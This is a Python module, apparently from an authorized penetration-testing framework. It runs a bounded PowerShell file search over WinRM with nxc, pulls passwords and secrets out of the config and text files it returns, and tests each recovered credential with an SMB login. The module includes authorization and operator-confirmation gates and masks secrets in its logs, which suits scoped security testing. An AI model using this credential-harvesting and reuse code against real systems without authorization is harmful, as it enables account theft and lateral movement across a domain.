"""Bounded, read-only Windows on-host search over an operator-selected WinRM root."""

from __future__ import annotations

import base64
import json
import re
import secrets
import tempfile

from .. import proof, states
from ..recommend import ParamSpec, values
from . import loot_rules
from ._reveal_common import loot_secrets
from .base import ExecutorContext, SecretReveal, StepRecord, ValidationExecutor
from .roast import _RE_NXC_AUTH_OK, _RE_NXC_PWNED


# PowerShell receives only a base64 JSON settings blob. Directory enumeration is
# streamed and every limit is checked *during* traversal. No command text is
# interpolated from the operator's path, which may contain quotes/metacharacters.
_SEARCH_PS = r"""
$c=ConvertFrom-Json ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('__CONFIG__')))
$q=New-Object System.Collections.Queue
$q.Enqueue(@([string]$c.root,0))
$entries=0; $files=0; $total=0; $partial=$false; $halt=$false
$start=[DateTime]::UtcNow
while($q.Count -gt 0 -and -not $halt) {
  if(([DateTime]::UtcNow-$start).TotalSeconds -ge [int]$c.deadline) {$partial=$true; break}
  $node=$q.Dequeue(); $dir=[string]$node[0]; $depth=[int]$node[1]
  try { $iterator=[IO.Directory]::EnumerateFileSystemEntries($dir) }
  catch { $partial=$true; continue }
  try {
    foreach($path in $iterator) {
      if(([DateTime]::UtcNow-$start).TotalSeconds -ge [int]$c.deadline) {$partial=$true; $halt=$true; break}
      $entries++
      if($entries -gt [int]$c.max_entries) {$partial=$true; $halt=$true; break}
      try { $attrs=[IO.File]::GetAttributes($path) }
      catch { $partial=$true; continue }
      if(($attrs -band [IO.FileAttributes]::ReparsePoint) -ne 0) {$partial=$true; continue}
      if(($attrs -band [IO.FileAttributes]::Directory) -ne 0) {
        if($depth -lt [int]$c.max_depth) {$q.Enqueue(@($path,$depth+1))}
        else {$partial=$true}
        continue
      }
__PREFILTER__
      $files++
      if($files -gt [int]$c.max_files) {$partial=$true; $halt=$true; break}
      try {
        $stream=[IO.File]::OpenRead($path)
        try {
          if($stream.Length -gt [int]$c.max_bytes) {$partial=$true; continue}
          if($total+$stream.Length -gt [int]$c.max_total_bytes) {$partial=$true; $halt=$true; break}
          $bytes=New-Object byte[] ([int]$stream.Length)
          $read=0
          while($read -lt $bytes.Length) {
            $n=$stream.Read($bytes,$read,$bytes.Length-$read)
            if($n -le 0) {break}
            $read+=$n
          }
          if($read -ne $bytes.Length) {$partial=$true; continue}
          $total+=$bytes.Length
        } finally {$stream.Dispose()}
        $p64=[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($path))
        $b64=[Convert]::ToBase64String($bytes)
        Write-Output ($c.nonce+'|F|'+$p64+'|'+$b64)
      } catch {$partial=$true}
    }
  } catch {$partial=$true}
}
Write-Output ($c.nonce+'|D|'+$entries+'|'+$files+'|'+$partial.ToString().ToLowerInvariant())
"""


# The name/extension prefilter ``_SEARCH_PS`` applies BEFORE a file is opened,
# kept as a replaceable segment (``__PREFILTER__``) so a second consumer
# (SECRETS-SCAN, which drives this same bounded reader) can substitute a
# rule-pack-driven filter without forking the traversal/limits/framing. The
# DEFAULT (this segment) is byte-for-byte what ``_SEARCH_PS`` always contained,
# so HOST-FILE-SEARCH's command is unchanged.
_PS_PREFILTER_LEGACY = r"""      $name=[IO.Path]::GetFileName($path).ToLowerInvariant()
      $ext=[IO.Path]::GetExtension($name)
      if($ext -notin @('.txt','.xml','.ini','.env','.config') -and
         $name -ne '.env' -and -not $name.StartsWith('.env.')) {continue}"""


def _positive_bounded(limit: int):
    def validate(value):
        try:
            n = int(value)
        except (TypeError, ValueError):
            return f"must be between 1 and {limit}"
        return None if 1 <= n <= limit else f"must be between 1 and {limit}"

    return validate


def _root_error(value):
    if not isinstance(value, str) or not re.match(r"^[A-Za-z]:\\", value):
        return "must be a local absolute Windows drive path"
    if "\x00" in value or ".." in value.replace("/", "\\").split("\\"):
        return "must be a local absolute Windows drive path"
    return None


def _search_command(
    root: str,
    *,
    max_depth: int,
    max_entries: int,
    max_files: int,
    max_bytes: int,
    max_total_bytes: int,
    deadline: int,
    nonce: str,
    prefilter=None,
    extra_settings=None,
) -> str:
    """Build the bounded search command.

    ``prefilter`` / ``extra_settings`` are the extension point for another
    consumer of this reader (see ``_PS_PREFILTER_LEGACY``): a replacement
    prefilter PowerShell segment and any extra JSON settings it reads. Both
    default to None, which yields the original HOST-FILE-SEARCH command
    unchanged; ``extra_settings`` can never override a core setting."""
    settings = {
        "root": root,
        "max_depth": max_depth,
        "max_entries": max_entries,
        "max_files": max_files,
        "max_bytes": max_bytes,
        "max_total_bytes": max_total_bytes,
        "deadline": deadline,
        "nonce": nonce,
    }
    for key, value in (extra_settings or {}).items():
        settings.setdefault(key, value)
    payload = base64.b64encode(json.dumps(settings).encode("utf-8")).decode("ascii")
    script = _SEARCH_PS.replace(
        "__PREFILTER__", _PS_PREFILTER_LEGACY if prefilter is None else prefilter)
    return script.replace("__CONFIG__", payload)


def _parse_output(stdout: str, nonce: str, max_files: int, max_bytes: int, max_total_bytes: int):
    rows = []
    done = None
    total = 0
    marker = nonce + "|"
    for line in (stdout or "").splitlines():
        if marker not in line:
            continue
        row = line.split(marker, 1)[1].strip()
        parts = row.split("|")
        if len(parts) == 3 and parts[0] == "F":
            try:
                path = base64.b64decode(parts[1], validate=True).decode("utf-8")
                data = base64.b64decode(parts[2], validate=True)
            except (ValueError, UnicodeError):
                continue
            if (
                len(data) <= max_bytes
                and len(rows) < max_files
                and total + len(data) <= max_total_bytes
            ):
                rows.append((path, data))
                total += len(data)
        elif len(parts) == 4 and parts[0] == "D":
            try:
                entries, files = int(parts[1]), int(parts[2])
            except ValueError:
                continue
            if parts[3] in {"true", "false"} and entries >= 0 and files >= 0:
                done = {"entries": entries, "files": files, "partial": parts[3] == "true"}
    return rows, done


class OnHostSearchExecutor(ValidationExecutor):
    technique = "HOST-FILE-SEARCH"
    technique_class = "host_file_search"
    terminal_kind = "secret_recovered"
    recovers_credentials = True
    mutating = False
    destructive = True  # remote PowerShell execution, even though the recipe only reads
    verified_recipe = True  # owned-lab WinRM read + named credential SMB reauth + cleanup
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset({states.S_LOOTED_CREDS})
    recipe_ref = "WinRM bounded file read -> secret rules -> named account SMB login"

    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        return [
            ParamSpec(
                "target_host",
                "target_host",
                "WinRM host to search.",
                finding.host or None,
                "Explicit in-scope host.",
            ),
            ParamSpec(
                "root",
                "free",
                "Windows directory root to search.",
                None,
                "Operator selects a readable local directory.",
                validator=_root_error,
            ),
            ParamSpec(
                "max_depth",
                "free",
                "Maximum directory depth.",
                3,
                "Bounded traversal.",
                validator=_positive_bounded(12),
            ),
            ParamSpec(
                "max_entries",
                "free",
                "Maximum entries traversed.",
                1000,
                "Bounded traversal.",
                validator=_positive_bounded(10000),
            ),
            ParamSpec(
                "max_files",
                "free",
                "Maximum candidate files.",
                32,
                "Bounded result size.",
                validator=_positive_bounded(256),
            ),
            ParamSpec(
                "max_bytes",
                "free",
                "Maximum bytes per file.",
                16384,
                "Bounded result size.",
                validator=_positive_bounded(65536),
            ),
            ParamSpec(
                "max_total_bytes",
                "free",
                "Maximum total bytes returned.",
                131072,
                "Bounded result size.",
                validator=_positive_bounded(1048576),
            ),
            ParamSpec(
                "deadline",
                "free",
                "Whole search deadline in seconds.",
                30,
                "Bounded traversal.",
                validator=_positive_bounded(120),
            ),
            ParamSpec(
                "reauth_target",
                "target_host",
                "SMB host for credential proof.",
                ctx.config.dc_ip,
                "A successful login is required for handoff.",
            ),
        ]

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"read-only WinRM file search on {v['target_host']} (bounded)",
            "inspect returned bytes privately; authenticate named credentials over SMB",
        ]

    def target_identity(self, ctx, finding, params):
        return ctx.config.resolve_target_identity(values(params)["target_host"])

    def revealed_secrets(self, artifact):
        return list(artifact.get("_reveal", []))

    def execute(self, ctx, finding, params):
        cfg = ctx.config
        v = values(params)
        artifact = {"_reveal": []}
        ctx._pending_reveal_artifact = artifact
        gate = {"classifier": "not_required", "op": None}
        mutation = {
            "applied": False,
            "rollback": {"performed": False, "method": None, "verified": True},
        }
        steps = []
        errors = []

        def finish(ok=False, done=None):
            fact = proof.build_terminal_fact(
                self.terminal_kind,
                ok=ok,
                predicate="bounded on-host file search recovered a named, authenticated account"
                if ok
                else "bounded on-host file search found no authenticated account",
                proof_token=proof.proof_token(
                    self.technique, cfg.domain, v["target_host"], "recovered" if ok else "none"
                ),
                extra={
                    "entries": done["entries"] if done else 0,
                    "files": done["files"] if done else 0,
                    "partial": done["partial"] if done else True,
                    "authenticated_accounts": sum(s.ok for s in steps if s.name == "reauth"),
                },
            )
            artifact.update(
                {
                    "steps": [s.as_step() for s in steps],
                    "gate": gate,
                    "mutation": mutation,
                    "terminal_fact": fact,
                    "complete": bool(ok),
                    "errors": errors,
                }
            )
            return artifact

        if not cfg.username or not (cfg.password or cfg.nt_hash):
            errors.append("missing_winrm_auth")
            return finish()
        verdict = ctx.authorizer.authorize("host_file_read", {"target_host": v["target_host"]})
        if verdict == "denied":
            gate.update(classifier="denied", op="host_file_read")
            errors.append("gate_denied:host_file_read")
            return finish()
        if verdict == "approved":
            gate.update(classifier="approved", op="host_file_read")
        if not ctx.destructive_confirmer.confirm(
            "host_file_search", {"target_host": v["target_host"]}
        ):
            errors.append("destructive_gate_denied:host_file_search")
            return finish()

        nonce = secrets.token_hex(12)
        command = _search_command(
            str(v["root"]),
            max_depth=int(v["max_depth"]),
            max_entries=int(v["max_entries"]),
            max_files=int(v["max_files"]),
            max_bytes=int(v["max_bytes"]),
            max_total_bytes=int(v["max_total_bytes"]),
            deadline=int(v["deadline"]),
            nonce=nonce,
        )
        auth_flag, auth_value = ("-H", cfg.nt_hash) if cfg.nt_hash else ("-p", cfg.password)
        argv = [
            "nxc",
            "winrm",
            str(v["target_host"]),
            "-d",
            cfg.domain,
            "-u",
            cfg.username,
            auth_flag,
            auth_value,
            "-X",
            command,
        ]
        ctx.output_dir.mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(
            prefix=".nxc-host-search-", dir=ctx.output_dir
        ) as nxc_path:
            env = {**(ctx.env or {}), "NXC_PATH": nxc_path}
            run = ctx.runner.run(
                argv, env=env, timeout=min(cfg.tool_timeout_s, int(v["deadline"]) + 15)
            )
            rows, done = _parse_output(
                run.stdout,
                nonce,
                int(v["max_files"]),
                int(v["max_bytes"]),
                int(v["max_total_bytes"]),
            )
            steps.append(
                StepRecord(
                    "read",
                    bool(done),
                    ["nxc", "winrm", str(v["target_host"]), "-X", "<bounded-private-search>"],
                    run.returncode,
                )
            )
            if not done:
                errors.append("search_no_completion_marker")
                return finish()
            if done["partial"]:
                errors.append("search_partial")
            seen = set()
            for path, data in rows:
                # Raw path and bytes stay in the private channel. A lone password
                # assignment is a reveal, never an authentication identity.
                for reveal in loot_secrets(self.technique, path, data):
                    artifact["_reveal"].append(
                        SecretReveal(
                            self.technique, "file_match_" + reveal.kind, path, reveal.value
                        )
                    )
                for candidate in loot_rules.extract_credentials(path, data):
                    key = (candidate.principal, candidate.secret)
                    if key in seen:
                        continue
                    seen.add(key)
                    principal = candidate.principal
                    if principal == "(unknown)":
                        continue
                    if "\\" in principal:
                        domain, user = principal.rsplit("\\", 1)
                    elif "@" in principal:
                        user, domain = principal.rsplit("@", 1)
                    else:
                        domain, user = cfg.domain, principal
                    login = [
                        "nxc",
                        "smb",
                        str(v["reauth_target"]),
                        "-d",
                        domain,
                        "-u",
                        user,
                        "-p",
                        candidate.secret,
                    ]
                    check = ctx.runner.run(login, env=env, timeout=cfg.tool_timeout_s)
                    good = (
                        check.returncode == 0
                        and not check.error
                        and not check.timed_out
                        and bool(
                            _RE_NXC_AUTH_OK.search(check.stdout or "")
                            or _RE_NXC_PWNED.search(check.stdout or "")
                        )
                    )
                    steps.append(
                        StepRecord(
                            "reauth",
                            good,
                            [
                                "nxc",
                                "smb",
                                str(v["reauth_target"]),
                                "-d",
                                domain,
                                "-u",
                                user,
                                "-p",
                                "***",
                            ],
                            check.returncode,
                        )
                    )
                    artifact["_reveal"].append(
                        SecretReveal(
                            self.technique,
                            "password" if good else "unverified_password",
                            principal,
                            candidate.secret,
                        )
                    )
        return finish(any(s.ok for s in steps if s.name == "reauth"), done)
